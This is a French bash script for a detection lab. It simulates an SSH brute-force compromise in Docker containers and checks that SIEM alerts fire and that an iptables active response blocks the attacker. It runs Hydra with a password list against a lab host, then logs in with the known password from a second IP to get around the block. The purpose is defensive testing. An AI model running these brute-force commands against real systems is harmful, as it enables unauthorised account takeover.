#!/bin/bash
# ==========================================================================
#  Scenario D - Compromission de compte par force brute SSH (T1110)
#  ADAPTATION LINUX : l'environnement du lab n'a pas de controleur de domaine
#  Windows ; ce scenario remplace les evenements Windows 4720/4728/4662/4769
#  du tableau 15ter par leur equivalent Linux (echecs puis succes SSH sur
#  auth.log). Hydra lance plusieurs tentatives d'authentification contre
#  SRV-LYON-FS01, dont une avec le bon mot de passe (compte compromis).
#  Regles attendues :
#   - 5760 (echec SSH) puis 5763 (force brute) -> reponse active firewall-drop
#   - 5715 (authentification SSH reussie : compte compromis)
# ==========================================================================
set -u
cd "$(dirname "$0")" && . ./lib.sh

TARGET=srv-lyon-fs01
TARGET_IP=10.200.30.20
USER=jdupont
GOOD=Soleil2024
ATT_IP=10.200.99.20     # attaquant (force brute)
ATT2_IP=10.200.99.30    # autre poste d'ou le compte compromis est reutilise
banner "Scenario D : Force brute SSH (T1110, adaptation Linux) sur SRV-LYON-FS01"
SINCE=$(now_utc)

info "Creation du compte cible $USER (le 'compte compromis' du scenario)"
docker exec "$TARGET" bash -c "id $USER >/dev/null 2>&1 || useradd -m -s /bin/bash $USER; echo '$USER:$GOOD' | chpasswd"
# Purge d'un eventuel blocage residuel d'un run precedent (sinon l'attaquant
# resterait bloque et ne genererait aucun echec)
docker exec "$TARGET" sh -c "iptables -S INPUT 2>/dev/null | grep '10.200.99.' | sed 's/^-A/-D/' | while read r; do iptables \$r 2>/dev/null; done; true"

# --- Phase 1 : force brute (que des faux mots de passe) ---------------------
# 12 faux mots de passe : assez d'echecs pour declencher 5763 (8 echecs/120s).
# La reponse active (firewall-drop) bloque alors l'IP de l'attaquant par iptables.
PWS="123456 password azerty admin root qwerty 111111 letmein monkey dragon 000000 abc123"
info "Phase 1 - Hydra : $(echo $PWS | wc -w) tentatives (toutes fausses) contre $TARGET_IP:22"
docker run --rm --network "$NET" --ip "$ATT_IP" --entrypoint sh -e PWS="$PWS" vanhauser/hydra:latest -c "
  printf '%s\n' \$PWS > /tmp/wl.txt
  hydra -l $USER -P /tmp/wl.txt -t 4 -I ssh://$TARGET_IP 2>&1
" | grep -iE "tasks|valid|target|completed" | head -5 || true

wait_alert 5760 "$SINCE" 60      # echecs d'authentification SSH
wait_alert 5763 "$SINCE" 60      # force brute detectee -> declenche firewall-drop

info "Reponse active : l'IP de l'attaquant est bloquee par iptables sur $TARGET"
docker exec "$TARGET" sh -c 'iptables -L INPUT -n 2>/dev/null | grep -i drop | head -3 || echo "  (regle non visible)"'

# --- Phase 2 : compromission reussie du compte -----------------------------
# Le bon mot de passe est desormais connu de l'attaquant. Il se connecte depuis
# une AUTRE machine (nouvelle IP, non bloquee par la reponse active de la phase 1).
# En production, l'authentification multifacteur (rapport section 9.3)
# arreterait cette etape malgre le mot de passe correct.
info "Phase 2 - Connexion reussie avec le mot de passe trouve, depuis une autre source"
sleep 3
docker run --rm --network "$NET" --ip "$ATT2_IP" --entrypoint sh vanhauser/hydra:latest -c "
  hydra -l $USER -p '$GOOD' -t 1 ssh://$TARGET_IP 2>&1
" | grep -iE "host:|login:|valid|successfully" | head -3 || true

wait_alert 5715 "$SINCE" 60      # authentification reussie : compte compromis
echo; recent_solaris "$SINCE"
